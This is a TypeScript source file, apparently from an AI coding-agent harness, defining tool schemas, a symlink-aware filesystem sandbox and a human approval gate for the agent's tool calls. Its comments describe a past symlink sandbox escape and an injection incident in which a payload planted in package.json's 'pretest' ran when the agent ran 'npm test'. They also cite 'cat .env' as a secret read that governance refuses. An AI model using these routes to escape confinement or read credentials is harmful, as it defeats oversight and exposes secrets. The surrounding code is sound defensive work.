/**
 * gnomon-core: Tool execution
 *
 * The declared tools in .gnomon/tools.toml, made real: schemas for the model,
 * an executor, a sandbox, and an approval gate.
 *
 * Outcome codes follow conformance/exit_codes.json, so a tool result maps to a
 * bucket the same way a process exit code does:
 *   0      result              — the tool ran
 *   2/3/4  refusal             — denied, out of sandbox, or not declared
 *   11     apparatus_failure   — the tool broke
 *
 * No dependencies.
 */

import { spawn, spawnSync } from "node:child_process";
import { StringDecoder } from "node:string_decoder";
import { safeGit, setGitSandbox, containerStarted, containerGone, dockerContainerGone, CONTAINER_ROOT_LABEL } from "./git_safe.js";
import { recordDegradation, type DegradationSink } from "./degradation.js";
import {
  readFileSync,
  writeFileSync,
  existsSync,
  statSync,
  readdirSync,
  realpathSync,
  Dirent,
  Stats,
  mkdirSync,
  rmSync,
  lstatSync,
  readlinkSync,
  mkdtempSync,
  rmdirSync
} from "node:fs";
import type { OsSandbox } from "gnomon-natives";
import { resolve, relative, isAbsolute, dirname, basename, join, sep, win32 as win32Path } from "node:path";
import { escapesBase } from "./rel_path.js";
import { globToRegExp, isRunScopePath, scopeGlobMatches } from "./run_write_scope.js";
import { buildScopedDockerPlan, type ScopedDockerPlan } from "./scoped_docker.js";
import { runScopedDockerLifecycle } from "./scoped_docker_lifecycle.js";
import { createHash, randomUUID } from "node:crypto";
import { fileURLToPath } from "node:url";
import { lookup as dnsLookupCb } from "node:dns";
import { homedir, tmpdir } from "node:os";
import { promisify } from "node:util";
import {
  GnomonConfig,
  type ExecMode,
  type McpServerDef,
  declaredTools,
  declaredKeyVars,
  isToolEnabled,
  recomputeManifest,
  toolMaxLines,
  isValidImageRef,
  resolveReadonlyBash,
} from "./config.js";
import { readOnlyBash, type ReadOnlyReading } from "./readonly_bash.js";
import { suppliedByStore } from "./credentials.js";
import { noteKeyVars, sessionKeyVars } from "./credential_pin.js";
import { proposeSkill, ProposalRefused, renderSkill, SkillProposal } from "./skills.js";
import { memoryProposeEnabled, memoryId, MEMORY_LIMITS } from "./memory.js";
import { outputGlimpse } from "./render.js";
import { adviseText, levelAtLeast, DEFAULT_SECRET_PATHS, type GovernanceFamily, type GovernanceLevel, type GovernanceLevels, type ProtectedPathLists } from "./governance.js";
import { compute, ComputeError } from "./compute.js";
import type { ImageAttachment, McpRegistry, McpToolInfo } from "./mcp.js";
import { computeObservationHash, evaluateComputerUseCall, type ComputerUsePolicy } from "./computer_use.js";
import {
  classifyMcpTarget,
  evaluateBrowserCall,
  frameUntrustedBrowserOutput,
  READ_ONLY_BROWSER_ACTIONS,
  type BrowserPolicy,
  type BrowserTurnState,
  type TaintTurnState,
} from "./browser_policy.js";
import {
  COMPAT_EDIT_PARAMETERS,
  fuzzyEdit,
  type EditMatchTier,
} from "./sweep_knobs.js";
import {
  HASHLINE_EDIT_DESCRIPTION,
  HASHLINE_EDIT_PARAMETERS,
  HASHLINE_READ_DESCRIPTION,
  anchoredLines,
  applyHashlineEditsDetailed,
  refreshedAnchorsNote,
  resolveEditMode,
  splitAnchorLines,
  type EditMode,
} from "./edit_hashline.js";
import {
  bashEnvDump,
  bashNetworkEgress,
  describeInvocation,
  ENV_DUMP_PATH,
  gitExecConfigs,
  gitIndexOps,
  isDryRunSegment,
  joinWords,
  programName,
  readShellCommand,
  repoCodeRuns,
  shellPathWords,
  shellSpellings,
  shellWriteTargets,
  MODE_CHANGERS,
  type GitClean,
  type ReadFilters,
  type RepoCodeRun,
  type WriteTarget,
} from "./shell.js";
import {
  containedMountPoints,
  appendFileIn,
  containedReadonlyPaths,
  ensureDirIn,
  readRegular,
  repoStateDir,
  restoreProtected,
  RootWriteError,
  snapshotProtected,
  writeFileIn,
  writeRegular,
} from "./root_fs.js";
import {
  HANDLE_BASH_PARAMETERS,
  JOB_DESCRIPTION,
  JOB_LIMITS,
  JOB_ACTIONS,
  JOB_KEYS,
  JOB_PARAMETERS,
  JOB_TOOL,
  countLines,
  frameHeader,
  resolveSoftTimeout,
  runningHint,
  type JobEvent,
  type JobKillReason,
} from "./soft_shell.js";
import {
  CONTAINER_ENV,
  containerBashDescription,
  containerShell,
  resolveSandboxProfile,
} from "./sandbox_profile.js";
import type { ChildProcess } from "node:child_process";
import { gnomonDataDir } from "./credentials.js";

/**
 * The roots host reads and writes of model-named files must stay under (sixth
 * review): none when sandbox = "off", which confines nothing.
 */
function fsRoots(ctx: Pick<ToolContext, "sandbox" | "root" | "extraRoots">): string[] {
  return ctx.sandbox === "off" ? [] : [ctx.root, ...(ctx.extraRoots ?? [])];
}

/** A model-named file's text, read only if it is a regular file under the roots. */
function readModelFile(ctx: Pick<ToolContext, "sandbox" | "root" | "extraRoots">, abs: string): string {
  return readRegular(fsRoots(ctx), abs).toString("utf-8");
}

/** A write or edit refused because the file there is not one gnomon will read. */
function unreadable(tool: "write" | "edit", path: string, err: unknown): ToolOutcome {
  return {
    code: TOOL_FAILED,
    content: `Could not read ${path}: ${err instanceof Error ? err.message : String(err)}`,
    summary: `${tool} ${path} — not a regular file`,
  };
}

/** Write a model-named file: never through a symlink, a hard link, or into a non-regular file. */
function writeModelFile(ctx: Pick<ToolContext, "sandbox" | "root" | "extraRoots" | "writeAllowRun" | "signal">, abs: string, text: string): void {
  if (ctx.writeAllowRun === undefined) {
    writeRegular(fsRoots(ctx), abs, text);
    return;
  }
  // An approval can finish after the scoped CLI has sealed its killed
  // record. The common synchronous mutation boundary is the final guard.
  if (ctx.signal?.aborted) throw new RootWriteError("Scoped invocation was cancelled before this file could be changed.");
  // An explicit task scope has a repository root even when the ordinary
  // role's file sandbox is "off". Preserve the scoped name: unlike
  // writeRegular's real-path resolution, writeFileIn's rooted walk never
  // deliberately follows a newly introduced symlink to another in-root file.
  let mode = 0o644;
  try {
    const st = lstatSync(abs);
    if (!st.isFile() || st.isSymbolicLink() || st.nlink !== 1 || (st.mode & 0o6000) !== 0) {
      throw new RootWriteError("Not a single-link regular file without setuid/setgid bits: " + abs);
    }
    mode = st.mode & 0o777;
  } catch (e) {
    if ((e as NodeJS.ErrnoException).code !== "ENOENT") throw e;
  }
  writeFileIn(ctx.root, abs, text, mode);
}

// ---------------------------------------------------------------------------
// Outcome codes
// ---------------------------------------------------------------------------

/**
 * The abort reason `gnomon task --deadline` stops a turn with. A turn, or a
 * command, aborted with it ended at the deadline, not at an operator's Esc.
 */
export const DEADLINE_ABORT = "gnomon:deadline";

export const TOOL_OK = 0;
/** The tool ran and the answer was negative (missing path). Still a result. */
export const TOOL_OK_EMPTY = 1;
export const TOOL_DENIED = 2;
export const TOOL_OUT_OF_SANDBOX = 3;
export const TOOL_NOT_DECLARED = 4;
export const TOOL_FAILED = 11;

/** What `[governance]` made of one call, on its tool_call record (CONTRACTS.md §36). */
export interface ToolGovernance {
  verdict: "allow" | "deny" | "ask";
  decision: "allow" | "deny" | "ask";
  rule: PolicyRule | "approval" | null;
  family: GovernanceFamily | null;
  level: GovernanceLevel | null;
  levelled?: Array<{ rule: PolicyRule | "approval"; family: GovernanceFamily; level: GovernanceLevel; verdict: "deny" | "ask" }>;
  /** The advise warning was appended to the tool result. */
  advised?: true;
}

/** Evidence from a scoped Docker attempt, not a claim that a plan ran.
 * image_id is the locally pinned image ID; the optional containment fields
 * are present only when the created container's configuration was verified.
 * A confirmed start is separate from cleanup and the tool's success/exit.
 */
export interface ScopedDockerOutcome {
  backend: "scoped_docker";
  status: "refused" | "unavailable" | "executed" | "start_unconfirmed" | "cleanup_unconfirmed";
  image_id?: string;
  source_read_only?: true;
  network?: "none";
  start_confirmed?: boolean;
  cleanup_confirmed?: boolean;
}

export interface ToolOutcome {
  /** Maps to a bucket via conformance/exit_codes.json */
  code: number;
  /** Present only under a declared `[governance]`: the verdict, the decision and the level. */
  governance?: ToolGovernance;
  /** Structural per-task denial, even when role governance is not declared. */
  write_allow_run_denied?: true;
  /** Metadata only for a scoped Docker attempt. */
  scoped_docker?: ScopedDockerOutcome;
  /** What goes back to the model as the tool message */
  content: string;
  /** One line for the transcript */
  summary: string;
  /**
   * Set when `.gnomon/` moved while this call ran. Only `bash` can do this —
   * `write` and `edit` refuse the surface outright — and it is reported rather
   * than prevented because the command is arbitrary shell. `skill` reports it
   * too, as a backstop: a proposal is not hashed, so a hash that moved means a
   * route its own checks did not name (LN8).
   */
  surface_drift?: SurfaceDrift;
  /**
   * Set when the worktree moved while this call ran. Only `bash` reports it,
   * and only observationally — the tree is stamped before and after, never
   * inferred from the command text.
   *
   * Deliberately NOT folded into `touchedFiles`/`verify.after`. Those are a
   * published enumeration (`"write" | "always"`), and since bash is enabled by
   * default, treating shell mutation as a write would collapse `"write"` into
   * `"always"` for any turn that ever shelled out — widening a declared value
   * without declaring it. This exists so the anti-flailing nudge can tell work
   * from idling; the verify gate keeps its own, narrower meaning.
   *
   * Three-valued for a command that ran: true, false, or null when the tree
   * could not be stamped on one side and nobody can say (worktreeMoved).
   * Undefined means no stamp was taken -- another tool, or a bash call refused
   * before it ran. Read `=== false` for "changed nothing", never `!value`:
   * null is falsy and is not an answer.
   */
  worktree_changed?: boolean | null;
  /**
   * The COMMAND's exit status, when the tool ran one.
   *
   * `code` answers "did the tool work" and is `TOOL_OK` for a command that ran
   * and exited 1 — which is correct, and is why a caller that wants to know
   * whether the WORK succeeded cannot read `code` alone. Undefined for every
   * tool that runs no command, and for a kill by signal, where there is no
   * status to report and guessing one would be worse than saying nothing.
   *
   * Structured rather than scraped from `summary`: the verify gate already
   * learned what a regex over that string costs when `exit null` parsed as a
   * clean zero.
   */
  shell_exit?: number;
  /**
   * How an `edit` under `variant = "compat"` found its text (sweep_knobs.ts):
   * `exact`, `whitespace` or `indentation`. Absent for every other edit.
   */
  edit_tier?: EditMatchTier;
  /**
   * Hosts a bash command reached under `network = false` because `[sandbox]
   * allow_package_index` lists them (shell.ts bashNetworkEgress). Absent when
   * the allowlist admitted nothing, which is every call of a surface without it.
   */
  package_index?: string[];
  /**
   * What the command printed, in one clause, for the line under its step in
   * the live trace (render.ts outputGlimpse). Display only: never sent to the
   * model, never recorded, never read by a gate. Absent for every tool but bash.
   */
  glimpse?: string;
  /** Validated multimodal image attachments returned by an MCP tool. */
  images?: ImageAttachment[];
  /** SHA-256 observation digest for browser / computer-use steps. */
  observationHash?: string;
  /** Set when this call ingested untrusted browser output. */
  tainted?: { source: string; origin?: string };
  /** Governance verdict metadata for `[browser]` or `[computer_use]` policy checks. */
  policyVerdict?: { schema: string; decision: "allow" | "ask" | "deny"; rule: string; auditDigest: string };
}

// ---------------------------------------------------------------------------
// Schemas
// ---------------------------------------------------------------------------

export interface ToolSchema {
  type: "function";
  function: {
    name: string;
    description: string;
    parameters: Record<string, unknown>;
  };
}

const obj = (
  props: Record<string, unknown>,
  required: string[]
): Record<string, unknown> => ({ type: "object", properties: props, required });

const str = (description: string) => ({ type: "string", description });

/** Parameter schemas for the tools this build implements. */
const IMPLEMENTED: Record<string, Record<string, unknown>> = {
  read: obj(
    {
      path: str("File or directory path, relative to the repository root"),
    },
    ["path"]
  ),
  bash: obj({ command: str("Shell command to run") }, ["command"]),
  task: obj(
    {
      role: str(
        "Role the sub-turn runs as. It gets that role's tools, not yours."
      ),
      instruction: str(
        "Everything the sub-turn needs. It starts with no history and cannot " +
          "see this conversation."
      ),
    },
    ["role", "instruction"]
  ),
  webfetch: obj(
    {
      url: str("Absolute http or https URL to retrieve as text"),
    },
    ["url"]
  ),
  note: obj(
    {
      text: str(
        "One short fact this run learned — what you tried, what failed, what " +
          "not to repeat. Later steps see it, including after compaction."
      ),
    },
    ["text"]
  ),
  todo: {
    type: "object",
    properties: {
      todos: {
        type: "array",
        description:
          "The complete checklist, replacing the previous one. Send every " +
          "item each time, not just the changed ones.",
        items: {
          type: "object",
          properties: {
            content: str("What the step is, in a few words"),
            status: {
              type: "string",
              enum: ["pending", "in_progress", "completed"],
              description: "At most one item may be in_progress.",
            },
          },
          required: ["content", "status"],
        },
      },
    },
    required: ["todos"],
    additionalProperties: false,
  },
  compute: obj(
    {
      expression: str(
        "Arithmetic to evaluate exactly, e.g. `19.99 * 3` or " +
          "`round(1234 / 7, 2)`. Operators + - * / % ^ and the functions " +
          "sqrt, abs, round, floor, ceil, min, max."
      ),
    },
    ["expression"]
  ),
  glob: obj(
    {
      pattern: str(
        "Glob over the path, e.g. `**/*.ts`, `src/**/test_*.py`. `*` stops " +
          "at a separator, `**` crosses them."
      ),
      path: str(
        "File or directory to search, relative to the root. Default: the root."
      ),
    },
    ["pattern"]
  ),
  grep: obj(
    {
      pattern: str("Regular expression to match against each line"),
      path: str("Directory to search under, relative to the root. Default: the root."),
      include: str("Only search files whose path matches this glob, e.g. `**/*.rs`"),
      ignore_case: {
        type: "boolean",
        description: "Match case-insensitively. Default: false.",
      },
    },
    ["pattern"]
  ),
  write: obj(
    {
      path: str("File path, relative to the repository root"),
      content: str("Full file contents to write"),
    },
    ["path", "content"]
  ),
  edit: obj(
    {
      path: str("File path, relative to the repository root"),
      old_text: str("Exact text to replace. Must appear exactly once."),
      new_text: str("Replacement text"),
    },
    ["path", "old_text", "new_text"]
  ),
  skill: obj(
    {
      name: str("Short name for the skill, e.g. 'rust test layout'"),
      body: str(
        "The instruction itself: what someone working in this repository " +
          "should know or do. Concrete and specific to this repository."
      ),
      description: str("One line summarising when this applies"),
      match: str(
        "Optional case-insensitive regular expression. The skill is loaded " +
          "only for turns whose input matches. Omit to always apply."
      ),
      roles: {
        type: "array",
        items: { type: "string" },
        description: "Roles this applies to. Omit for all roles.",
      },
    },
    ["name", "body"]
  ),
};

/**
 * `skill`'s schema when `[memory] propose = true`: the same required fields as
 * before, plus `kind` (skill or memory) and `rationale`. Without the key the
 * schema is IMPLEMENTED.skill itself, the same object, so a surface that
 * declares nothing offers the model the same bytes as before.
 */
function skillParameters(memoryPropose?: boolean): Record<string, unknown> {
  if (!memoryPropose) return IMPLEMENTED.skill!;
  const base = IMPLEMENTED.skill as { properties: Record<string, unknown>; required: string[] };
  return obj(
    {
      ...base.properties,
      kind: {
        type: "string",
        enum: ["skill", "memory"],
        description:
          "skill (default) proposes a how-to note. memory proposes a short durable fact about this " +
          "repository (name, one-line description, body): a person must accept it before it is kept.",
      },
      rationale: str("Why this is worth keeping, shown to the person who decides."),
    },
    base.required
  );
}

/**
 * `read`'s schema under a declared window (`max_lines`, CX3): the same `path`,
 * plus `offset` and `limit`. Without a window it is IMPLEMENTED.read itself,
 * the same object, so a surface that declares nothing offers the model the
 * same bytes as before.
 */
export function readParameters(window?: number): Record<string, unknown> {
  if (!window) return IMPLEMENTED.read;
  const base = IMPLEMENTED.read as { properties: Record<string, unknown>; required: string[] };
  return obj(
    {
      ...base.properties,
      offset: { type: "integer", description: "Line number to start at, 1-based. Default: 1." },
      limit: { type: "integer", description: `Lines to return, at most ${window} (the default).` },
    },
    base.required
  );
}

/**
 * A built-in tool's parameter schema as offered under this read window and
 * edit variant, or undefined for a name this build does not implement. The
 * default variant is IMPLEMENTED.edit itself, the same object, so a surface
 * that declares none offers the same bytes as before.
 */
function parametersFor(
  name: string,
  readWindow?: number,
  editVariant?: EditMode,
  /** bash soft_timeout = "handle": bash takes `interactive`, and `job` exists. */
  softShell?: boolean,
  /** `[memory] propose = true`: the `skill` tool also proposes memory entries. */
  memoryPropose?: boolean
): Record<string, unknown> | undefined {
  // `job` is never declared: buildToolSet offers it beside bash under
  // soft_timeout = "handle" (soft_shell.ts). Known here for the schema repair.
  if (name === JOB_TOOL) return JOB_PARAMETERS;
  if (name === "bash" && softShell) return HANDLE_BASH_PARAMETERS;
  if (!Object.prototype.hasOwnProperty.call(IMPLEMENTED, name)) return undefined;
  if (name === "edit" && editVariant === "compat") return COMPAT_EDIT_PARAMETERS;
  if (name === "edit" && editVariant === "hashline") return HASHLINE_EDIT_PARAMETERS;
  if (name === "skill") return skillParameters(memoryPropose);
  return name === "read" ? readParameters(readWindow) : IMPLEMENTED[name];
}

export interface ToolSet {
  schemas: ToolSchema[];
  /**
   * MCP servers the surface declares.
   *
   * The names of MCP servers the surface declares (wired by connectMcp /
   * ctx.mcp). Their discovered tools are merged into `schemas` when connected;
   * this list is what the startup summary counts, and what names a server whose
   * tools are absent because it did not connect — never silently dropped.
   */
  mcp_declared: string[];
  /** Declared but switched off in the surface */
  disabled: string[];
  /** Declared and enabled, but not implemented by this build */
  unimplemented: string[];
  /** Enabled, but not in this role's allow-list */
  withheld: string[];
}

/**
 * Build the tool schemas sent to the model.
 *
 * A declared tool that cannot be offered is named in `disabled` or
 * `unimplemented` rather than quietly left out: system.md forbids silently
 * shortening the tool list.
 */
export function buildToolSet(
  config: GnomonConfig,
  role?: string,
  mcpTools: McpToolInfo[] = []
): ToolSet {
  const schemas: ToolSchema[] = [];
  const disabled: string[] = [];
  const unimplemented: string[] = [];
  const withheld: string[] = [];

  // A role may narrow the tool list. Absent means "everything declared";
  // an empty list means none, which is how a verifier that runs the suite
  // but must not write is expressed.
  const allowed = role ? config.roles[role]?.tools : undefined;
  const roleLimited = Array.isArray(allowed);
  const readWindow = toolMaxLines(config, "read");
  const editVariant = resolveEditMode(config);
  const handle = resolveSoftTimeout(config) === "handle";
  const container = resolveSandboxProfile(config) === "container";

  for (const tool of declaredTools(config)) {
    // Not a declarable tool (soft_shell.ts). Unimplemented, as on master,
    // unless bash's soft_timeout offers it below.
    if (tool.name === JOB_TOOL) {
      if (!handle) unimplemented.push(tool.name);
      continue;
    }
    if (roleLimited && !allowed!.includes(tool.name)) {
      withheld.push(tool.name);
      continue;
    }
    if (!isToolEnabled(config, tool.name)) {
      disabled.push(tool.name);
      continue;
    }
    const parameters = parametersFor(tool.name, readWindow, editVariant, handle, memoryProposeEnabled(config));
    if (!parameters) {
      unimplemented.push(tool.name);
      continue;
    }
    // `[sandbox] profile = "container"` runs bash under /bin/bash where it
    // exists, so the scaffold's "/bin/sh, not bash" sentence is replaced
    // (sandbox_profile.ts); any other description is the surface's own.
    // `edit_format = "hashline"` changes what read shows and edit takes, so
    // the two descriptions say that (edit_hashline.ts).
    const description =
      tool.name === "bash" && container
        ? containerBashDescription(tool.description ?? tool.name, containerShell())
        : editVariant === "hashline" && tool.name === "read"
          ? HASHLINE_READ_DESCRIPTION
          : editVariant === "hashline" && tool.name === "edit"
            ? HASHLINE_EDIT_DESCRIPTION
            : (tool.description ?? tool.name);
    schemas.push({
      type: "function",
      function: {
        name: tool.name,
        description,
        parameters,
      },
    });
  }

  // soft_timeout = "handle" (soft_shell.ts): `job` beside an offered bash, in
  // its sorted place, for every role offered bash -- a role that may run a
  // command may wait on it. Nothing is added otherwise, so the schemas are
  // master's.
  if (handle && schemas.some((t) => t.function.name === "bash")) {
    const at = schemas.findIndex((t) => t.function.name > JOB_TOOL);
    const job: ToolSchema = { type: "function", function: { name: JOB_TOOL, description: JOB_DESCRIPTION, parameters: JOB_PARAMETERS } };
    schemas.splice(at === -1 ? schemas.length : at, 0, job);
  }

  // MCP tools discovered from connected servers. Gated like any other tool: a
  // role with a `tools` list must name the tool, or its server (`mcp__<server>`)
  // to take all of that server's tools.
  //
  // Sorted, byte-wise, like the declared tools above (GV17). They arrive in
  // connection order, which is `[mcp_servers.*]` declaration order -- a TOML
  // table, unordered by the TOML spec -- and within a server in whatever order
  // its `tools/list` answered, which is the server's business and can change
  // between its versions or machines. Either one moved the tools JSON, so the
  // same surface sent different prompt bytes and missed the provider's cache.
  const mcpSorted = [...mcpTools].sort((a, b) => (a.name < b.name ? -1 : a.name > b.name ? 1 : 0));
  for (const mt of mcpSorted) {
    const serverKey = `mcp__${mt.server}`;
    if (roleLimited && !allowed!.includes(mt.name) && !allowed!.includes(serverKey)) {
      withheld.push(mt.name);
      continue;
    }
    schemas.push({
      type: "function",
      function: {
        name: mt.name,
        description: mt.description ?? mt.name,
        parameters: mt.inputSchema as Record<string, unknown>,
      },
    });
  }

  const mcp = (config.tools.mcp_servers ?? {}) as Record<string, unknown>;
  return {
    schemas,
    disabled,
    unimplemented,
    withheld,
    mcp_declared: Object.keys(mcp),
  };
}

// ---------------------------------------------------------------------------
// Sandbox
// ---------------------------------------------------------------------------

export type SandboxLevel = "off" | "confined" | "strict";

/**
 * Resolve a model-supplied path inside the repository root.
 *
 * Returns null when the path escapes the root under confined/strict. The check
 * is on the *resolved* path, so `../` and absolute paths are both caught.
 */
export function resolveInRoot(
  root: string,
  path: string,
  sandbox: SandboxLevel,
  extraRoots: string[] = []
): string | null {
  const abs = isAbsolute(path) ? resolve(path) : resolve(root, path);
  if (sandbox === "off") return abs;

  // Compare real paths, not written ones. `resolve()` is pure string algebra:
  // it collapses `..` and nothing else, so a symlink inside the repository
  // pointing anywhere on the filesystem passed this check untouched. That was
  // a full escape in both directions — `read link-to-outside.txt` returned a
  // file the repository does not contain, and `write linked-dir/f` created one
  // outside the root while sandbox was set to "confined".
  //
  // The root is realpath'd too, so a checkout reached through a symlinked
  // parent (a home directory on another volume, a /tmp that is really
  // /private/tmp) still resolves to itself rather than looking like an escape.
  const realAbs = realpathOfNearest(abs);
  // Every granted root is checked the same way the repository root is: real
  // paths, so a symlink cannot smuggle a path into a granted root any more
  // than it can into this one.
  for (const candidate of [root, ...extraRoots]) {
    const realRoot = realpathOrSelf(resolve(candidate));
    const rel = relative(realRoot, realAbs);
    if (!escapesBase(rel)) return abs;
  }
  return null;
}

/**
 * The OS's own realpath on Windows. The JS implementation walks components
 * lexically and neither expands 8.3 short names nor canonicalises case, so
 * `GNOMON~1\roles.toml` and `.GNOMON\roles.toml` could both be judged
 * outside the surface they are inside. POSIX keeps the JS one it always used.
 */
const realpath: (p: string) => string =
  process.platform === "win32" ? (p) => realpathSync.native(p) : (p) => realpathSync(p);

/** realpath, falling back to the path itself when it does not exist yet. */
function realpathOrSelf(p: string): string {
  try {
    return realpath(p);
  } catch {
    return p;
  }
}

/**
 * Real path of `abs`, resolving whatever part of it already exists.
 *
 * A write names a file that is usually absent, so `realpathSync` on it throws
 * and would leave the check with nothing to compare. Walking up to the
 * nearest existing ancestor and re-attaching the remainder resolves every
 * symlink on the path that could redirect the write, which is the part that
 * matters — the final component cannot itself be a symlink if it does not
 * exist.
 */
function realpathOfNearest(abs: string): string {
  const parts: string[] = [];
  let cur = abs;
  for (let i = 0; i < 64; i++) {
    // A DANGLING symlink makes realpathSync throw, and the fallback below then
    // returns the lexical path — so `src/link.txt -> ../../escaped.txt` looked
    // like it lived in src/ to every guard built on this, write_allow included.
    // Resolve the link by hand before giving up on it: a link that does not
    // point anywhere yet still decides where the write lands.
    try {
      if (lstatSync(cur).isSymbolicLink()) {
        const target = resolve(dirname(cur), readlinkSync(cur));
        // Guard the recursion the same way the loop is guarded.
        const resolved = i < 32 ? realpathOfNearest(target) : target;
        return parts.length > 0 ? join(resolved, ...parts) : resolved;
      }
    } catch {
      /* not a link, or unreadable — fall through to the ordinary path */
    }
    try {
      return parts.length > 0 ? join(realpath(cur), ...parts) : realpath(cur);
    } catch {
      const parent = dirname(cur);
      if (parent === cur) return abs; // reached the filesystem root
      parts.unshift(cur.slice(parent.length + 1));
      cur = parent;
    }
  }
  return abs;
}

// ---------------------------------------------------------------------------
// Approval
// ---------------------------------------------------------------------------

export type ApprovalGate = "never" | "on_write" | "always";

/** A pending tool call awaiting the user's decision. */
export interface ApprovalRequest {
  tool: string;
  /** One-line description, e.g. `write src/x.ts (+12 −3)` */
  summary: string;
  /** Multi-line preview: a diff, or the command about to run */
  preview: string[];
  /**
   * Why this call is asked although the gate or a standing approval would have
   * let it run unasked: `[approval] after_refusal` (after_refusal.ts). Set, a
   * standing approval does not answer it; absent, nothing about the request
   * changed.
   */
  escalated?: string;
}

export type Approver = (req: ApprovalRequest) => Promise<boolean>;

/**
 * Whether the agent may edit its own `.gnomon/` surface this session, set by
 * the human via `/allow`. `strict` (default) keeps the surface a human-only
 * act — the pillar. `custom` lets the agent write it but each edit is approved;
 * `all` is standing consent. A consented surface write still moves the hash
 * loudly, so the change stays auditable. Never set by the agent itself.
 */
export type SurfaceConsent = "strict" | "custom" | "all";

/** Tools that can change something outside the model's own context. */
/**
 * Tools whose call is gated under `approval.gate = "on_write"`.
 *
 * Exported because `/explain approval` used to carry its own literal copy —
 * ["bash","write","edit","skill"] — which omitted `webfetch` and `task`, so the
 * command that exists to tell an operator what is gated named two gated tools
 * as ungated. One list, one truth.
 */
export const MUTATING = new Set(["bash", "write", "edit", "skill", "webfetch", "task"]);

/**
 * Tools that may run CONCURRENTLY with each other.
 *
 * Deliberately narrower than "not MUTATING". A tool qualifies only if running
 * two of them at once cannot change the result of either: no filesystem writes,
 * no process spawning, no network, no shared harness state. `todo` and `note`
 * are excluded despite being harmless to the repository, because they mutate
 * session state and two concurrent writers would race for last-write-wins.
 * `mcp__*` is excluded because this harness cannot know what a foreign server
 * does.
 *
 * Recon is where a turn's calls actually bunch -- reading five files to decide
 * what to change -- so this is where the wall-clock is, and it is exactly the
 * set that is safe.
 *
 * Determinism is preserved by assembling results in DECLARED order regardless
 * of completion order, so a surface still produces the same transcript.
 */
export const CONCURRENT_SAFE = new Set(["read", "glob", "grep", "compute"]);

/** Whether a batch of calls may be executed together. */
export function concurrentSafe(name: string): boolean {
  return CONCURRENT_SAFE.has(name);
}

/** Whether a call needs sign-off under the configured gate. */
/**
 * Whether a call needs sign-off under the configured gate.
 *
 * The three gates are the three ways to run the loop:
 *
 *   always   — every tool call asks, reads and searches included. Consent
 *              after every action.
 *   on_write — only calls that can change something ask. Consent per change.
 *   never    — nothing asks. Unattended.
 *
 * Every tool must consult this, not only the mutating ones. `always` used to
 * be reached exclusively from `bash`, `write`, `edit` and `skill`, which are
 * the same four `on_write` stops — so the two settings behaved identically and
 * `always` was a documented dial that turned nothing. policy.toml already says
 * what that is worth: a surface documenting a setting no code reads is worse
 * than one that omits it, because it invites you to tune something that
 * cannot move.
 */
export function needsApproval(tool: string, gate: ApprovalGate): boolean {
  if (gate === "always") return true;
  if (gate === "never") return false;
  // on_write: bash is included because a command can write anything.
  return MUTATING.has(tool);
}

/**
 * `[approval] readonly_bash = "allow"` (opt-in; default "ask"): under `gate =
 * "on_write"`, a bash call readonly_bash.ts proves read-only -- `ls`, `cat x`,
 * `rg foo`, `git status`, `git log | head` -- is not a mutating call, so the
 * gate does not ask. Returns the reading when the gate is lifted, else null.
 *
 * It only ever lifts the GATE. Every precheck (bash_deny, bash_allow, the
 * sandbox, network, secret paths, governance levels) runs before this is
 * consulted, so a read-only `cat .env` under [governance] is still refused.
 * `always` asks for every call, read-only or not, and an escalated call
 * (`after_refusal`, which runs it under "always") is asked as before.
 */
export function readonlyBashExempt(
  tool: string,
  args: Record<string, unknown>,
  ctx: ReadonlyBashContext
): ReadOnlyReading | null {
  if (tool !== "bash" || ctx.gate !== "on_write") return null;
  if (resolveReadonlyBash(ctx.config) !== "allow") return null;
  // git is read-only only in the project's own repository, so the reader is
  // told where the line runs. Without a root, git is not read-only.
  const where = ctx.root ? { root: ctx.root, cwd: ctx.bashCwd === undefined ? ctx.root : ctx.bashCwd } : undefined;
  const reading = readOnlyBash(args.command, where);
  return reading.readonly ? reading : null;
}

/** What readonlyBashExempt reads: the gate and config, and where the line runs (ToolContext.root, .bashCwd). */
export type ReadonlyBashContext = Pick<ToolContext, "gate" | "config"> & Partial<Pick<ToolContext, "root" | "bashCwd">>;

/** Whether this call asks under the gate: needsApproval, less a read-only bash call `readonly_bash` lifts. */
export function callNeedsApproval(
  tool: string,
  args: Record<string, unknown>,
  ctx: ReadonlyBashContext
): boolean {
  return needsApproval(tool, ctx.gate) && readonlyBashExempt(tool, args, ctx) === null;
}

/** What a decision the setting lifted says, in its reason. */
export function readonlyBashReason(reading: ReadOnlyReading): string {
  return (
    `[approval] readonly_bash = "allow": gate = "on_write" does not ask before a bash call read as read-only ` +
    `(${reading.programs.join(", ")}); no rule refuses it`
  );
}

/**
 * `[approval] repo_code = true`: a bash call that runs repository-defined code
 * -- package.json scripts through `npm test`, `npm install`'s lifecycle
 * scripts, a Makefile, `pip install -e .` (shell.ts, repoCodeRuns) -- asks a
 * person first, whatever `gate` says. Off unless declared.
 *
 * Why it exists, and why it is opt-in: INJ-2026-11 planted its payload as
 * package.json's `pretest`, and `npm test` ran it on every surface without a
 * container (0 of 40 blocked). The call names `npm test`; what runs is in the
 * repository. No rule over the command line can judge that code, so this one
 * does not try: it makes the call visible and puts it to a person. Asking on
 * every `npm test` is a cost an unattended surface would not choose by
 * default. Only a sandbox (`exec = "docker"`) contains what the script does.
 */
export function repoCodeAsks(ctx: ToolContext): boolean {
  if (ctx.levelledAsk) return false;
  return (ctx.config?.policy as { approval?: { repo_code?: unknown } } | undefined)?.approval?.repo_code === true;
}

/**
 * What the person asked about a call is told about the repository code it
 * runs: the runner and what it runs, and for the npm family the scripts from
 * package.json at the root that would run, as the file spells them.
 */
export function repoCodeNote(runs: RepoCodeRun[], root: string): string[] {
  if (runs.length === 0) return [];
  let scripts: Record<string, unknown> = {};
  if (runs.some((r) => r.scripts)) {
    try {
      const pkg = JSON.parse(readFileSync(join(root, "package.json"), "utf-8")) as { scripts?: Record<string, unknown> };
      scripts = pkg.scripts && typeof pkg.scripts === "object" ? pkg.scripts : {};
    } catch {
      scripts = {};
    }
  }
  const lines: string[] = [];
  for (const r of runs) {
    lines.push(`runs repository-defined code: ${r.what} (${r.command.slice(0, 120)})`);
    for (const name of r.scripts ?? []) {
      const body = scripts[name];
      if (typeof body === "string") lines.push(`  ${name}: ${body.replace(/\s+/g, " ").slice(0, 160)}`);
    }
  }
  return lines;
}

/**
 * Ask for a read-only call, when the gate is strict enough to want one.
 *
 * Returns null when the call may proceed, or the refusal to hand back. Reads
 * and searches share this because under `always` the reason to stop is the
 * same for all of them, and it is not that they might change something.
 */
